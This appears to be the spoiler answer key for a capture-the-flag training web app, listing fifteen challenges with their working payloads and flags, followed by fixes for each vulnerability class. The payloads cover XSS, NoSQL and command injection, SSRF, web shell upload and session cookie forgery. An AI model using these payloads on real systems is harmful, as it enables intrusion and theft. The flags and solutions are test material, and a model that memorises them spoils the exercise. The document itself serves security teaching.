# Answer key (spoilers) — doom.py

| # | Challenge | Category | Solution | Flag |
|---|---|---|---|---|
| 1 | Gatecrasher | Auth / NoSQLi | On the sign-in form, use dev tools or Burp to send a field named `password[$gt]` with an empty value instead of `password`, with `name=admin` | `FLAG{operators_open_doors}` |
| 2 | Mirror Mirror | Reflected XSS | Search `<img src=x onerror=alert(1)>` | `FLAG{reflected_in_neon}` |
| 3 | Graffiti Wall | Stored XSS | The filter blocks `script`, `onerror`, `onload`. Post a review like `<details open ontoggle=alert(1)>x</details>` | `FLAG{ink_that_executes}` |
| 4 | Bargain Hunter | Business logic | In dev tools, edit the hidden `price` field before adding to cart, then place the order | `FLAG{never_trust_the_client}` |
| 5 | Anti-Matter | Business logic | Add an item with quantity `-5` (the field allows negative numbers) alongside a positive item, then place the order | `FLAG{less_than_nothing}` |
| 6 | Peeping Tom | IDOR | Visit `/order/1337` while signed in as anyone but admin | `FLAG{not_your_parcel}` |
| 7 | Backstage Pass | Broken access control | Read `/robots.txt`, visit `/staff-portal`, then in dev tools change the `role` cookie from `guest` to `staff` and reload | `FLAG{crumbs_of_power}` |
| 8 | Wrong Turn | Open redirect | Visit `/login?next=//example.com` and sign in | `FLAG{two_slashes_astray}` |
| 9 | The Vault | Session forgery | `pip install "flask-unsign[wordlist]"`; crack or guess the secret (`sunshine`); run `flask-unsign --sign --cookie "{'user':'YOUR_NAME','role':'owner'}" --secret sunshine` (use your own username); set that as your `session` cookie; visit `/vault` | `FLAG{signed_sealed_forged}` |
| 10 | Self Promotion | Mass assignment | On sign-up, add an extra form field `role=admin` (e.g. with a proxy or a custom form), then sign in | `FLAG{assign_yourself_admin}` |
| 11 | Trusted Origin | Header spoofing | Visit `/internal/metrics` with a request header `X-Forwarded-For: 127.0.0.1` (dev tools' request-blocking/override, curl, or a proxy) | `FLAG{x_forwarded_for_lies}` |
| 12 | Trojan Horse | File upload | Upload a file named `shell.png.php` at `/avatar` | `FLAG{double_extension_trouble}` |
| 13 | Echo Chamber | Command injection | At `/ping` enter `x | cat flag.txt` | `FLAG{pipes_carry_secrets}` |
| 14 | Fetch Me Local | SSRF | At `/preview` enter `http://127.1/admin` | `FLAG{server_fetches_anywhere}` |
| 15 | Combination Lock | Rate limiting | Script POSTs of `pin=000`..`999` to `/lock` with your session cookie | `FLAG{no_limit_no_lock}` |

Every exploit shows its flag on the page; submit it on the mission card. For missions 1, 8 and 10, sign back in as yourself first.

## Fixes for each class
- **File upload**: allow-list the final extension, check file content, store uploads outside the web root.
- **Command injection**: never build shell strings from input; pass an argument list with no shell.
- **SSRF**: allow-list destinations and check the resolved IP address, not the text of the URL.
- **Rate limiting**: limit attempts per account and lock out after repeated failures.
- **NoSQL injection**: reject non-string values for fields used in a query; use a schema validator.
- **XSS**: escape all output (don't mark template variables as `safe`); add a Content-Security-Policy header.
- **Business logic**: always recompute prices and validate quantities server-side against the product catalogue.
- **IDOR**: check that the requesting user owns the resource before returning it.
- **Broken access control**: enforce roles on the server for every sensitive route, never rely on obscurity or a client-set cookie.
- **Open redirect**: only allow redirects to a fixed allow-list of local paths.
- **Session forgery**: use a long random `SECRET_KEY`, rotate it, and keep sensitive authorization checks server-side rather than trusting client-held tokens.
- **Mass assignment**: explicitly whitelist which fields a client can set, never merge raw request data into a database document.
- **Header spoofing**: only trust `X-Forwarded-For` (or similar) when it's set by a proxy you control, and strip it from client requests at the edge.
